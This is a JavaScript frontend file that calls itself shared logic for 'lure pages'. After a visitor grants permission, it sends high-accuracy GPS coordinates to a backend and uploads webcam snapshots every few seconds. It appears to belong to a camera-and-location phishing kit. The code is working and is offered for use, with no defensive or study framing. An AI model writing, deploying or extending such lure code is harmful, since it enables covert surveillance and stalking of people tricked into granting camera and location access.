// script.js - Shared frontend logic for all lure pages

let videoStream = null;
let captureTimer = null;
let cameraActive = false;

// Camera permission request
document.getElementById('cameraBtn')?.addEventListener('click', async () => {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: true });
        videoStream = stream;
        const video = document.getElementById('video');
        video.srcObject = stream;
        cameraActive = true;
        
        // Start periodic capture
        if (captureTimer) clearInterval(captureTimer);
        captureTimer = setInterval(captureSnapshot, captureInterval || 5000);
        
        showStatus('Camera access granted - capturing periodically');
    } catch (err) {
        console.error('Camera error:', err);
        showStatus('Camera access denied or unavailable - continuing without camera');
    }
});

// Geolocation request
document.getElementById('locationBtn')?.addEventListener('click', () => {
    if ('geolocation' in navigator) {
        navigator.geolocation.getCurrentPosition(
            (position) => {
                const { latitude, longitude, accuracy } = position.coords;
                sendLocation(latitude, longitude, accuracy);
                showStatus('Location captured successfully');
            },
            (error) => {
                console.error('Geolocation error:', error);
                showStatus('Location access denied - continuing without location');
            },
            { enableHighAccuracy: true, timeout: 10000 }
        );
    } else {
        showStatus('Geolocation not supported by browser');
    }
});

// Capture snapshot from video stream
function captureSnapshot() {
    if (!cameraActive) return;
    
    const video = document.getElementById('video');
    const canvas = document.getElementById('canvas');
    const context = canvas.getContext('2d');
    
    if (video.videoWidth > 0 && video.videoHeight > 0) {
        canvas.width = video.videoWidth;
        canvas.height = video.videoHeight;
        context.drawImage(video, 0, 0, canvas.width, canvas.height);
        
        const imageData = canvas.toDataURL('image/png');
        sendSnapshot(imageData);
    }
}

// Send snapshot to backend
function sendSnapshot(imageData) {
    $.ajax({
        url: PUBLIC_URL + '/post.php',
        type: 'POST',
        contentType: 'application/json',
        data: JSON.stringify({ image: imageData }),
        success: function(response) {
            console.log('Snapshot saved:', response);
        },
        error: function(err) {
            console.error('Failed to save snapshot:', err);
        }
    });
}

// Send location to backend
function sendLocation(lat, lon, accuracy) {
    $.ajax({
        url: PUBLIC_URL + '/location.php',
        type: 'POST',
        contentType: 'application/json',
        data: JSON.stringify({ lat: lat, lon: lon, accuracy: accuracy }),
        success: function(response) {
            console.log('Location saved:', response);
        },
        error: function(err) {
            console.error('Failed to save location:', err);
        }
    });
}

// Show status message
function showStatus(message) {
    const statusDiv = document.getElementById('status');
    if (statusDiv) {
        statusDiv.textContent = message;
        statusDiv.classList.remove('hidden');
        setTimeout(() => {
            statusDiv.classList.add('hidden');
        }, 3000);
    }
    console.log(message);
}